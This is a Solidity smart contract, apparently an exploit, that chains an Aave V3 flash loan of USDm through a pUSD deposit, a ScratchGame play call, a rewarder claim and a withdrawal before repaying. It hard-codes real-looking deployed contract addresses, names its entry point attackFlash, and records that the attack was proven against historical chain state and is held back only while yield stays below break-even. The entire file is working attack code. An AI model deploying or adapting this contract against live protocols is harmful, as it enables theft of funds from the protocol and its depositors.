// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IPUSDX is IERC20X {
    function deposit(uint256 assets, address receiver) external returns (uint256);
    function withdraw(uint256 assets, address receiver) external;
}

interface IGameX {
    function play() external;
}

interface IRewarderX {
    function claim(address recipient) external;
}

interface IAavePoolX {
    function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external;
}

/// EX-77 atomic Aave V3 USDm flashloan -> pUSD deposit -> ScratchGame.play() -> rewarder.claim -> withdraw -> repay.
/// Mechanics proven at historical block 33181738 and at future warped state; NO-GO at live state 35105418
/// because pendingYieldAssets is below break-even (script guard aborts). No keys/state stored here.
contract Ex77Borrower {
    address constant USDM   = 0xFAfDdbb3FC7688494971a79cc65DCa3EF82079E7;
    address constant PUSD   = 0x4fd02a1A80923cE1D7E70A8719421431Ea286941;
    address constant GAME   = 0xe237cbd7a4A758250b0906EBf2BaBa8CDd88B7C6;
    address constant REWARD = 0x30995ba1eFfEFd23d29d8D97410A0d4be080657b;
    address constant AAVE   = 0x7e324AbC5De01d112AfC03a584966ff199741C28;

    uint256 public lastProfit;

    function attackFlash(uint256 amount) external {
        IAavePoolX(AAVE).flashLoanSimple(address(this), USDM, amount, "", 0);
        lastProfit = IERC20X(USDM).balanceOf(address(this));
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return 0x150b7a02;
    }

    function executeOperation(address asset, uint256 amount, uint256 premium, address initiator, bytes calldata)
        external
        returns (bool)
    {
        require(msg.sender == AAVE, "EX77: only Aave pool");
        require(asset == USDM && initiator == address(this), "EX77: bad flashloan");
        IERC20X(USDM).approve(PUSD, type(uint256).max);
        IPUSDX(PUSD).deposit(amount, address(this));
        IPUSDX(PUSD).approve(GAME, 3e18);
        IGameX(GAME).play();
        IRewarderX(REWARD).claim(address(this));
        uint256 pbal = IPUSDX(PUSD).balanceOf(address(this));
        require(pbal > 0, "EX77: no pUSD to withdraw");
        IPUSDX(PUSD).withdraw(pbal, address(this));
        IERC20X(USDM).approve(AAVE, amount + premium);
        return true;
    }
}
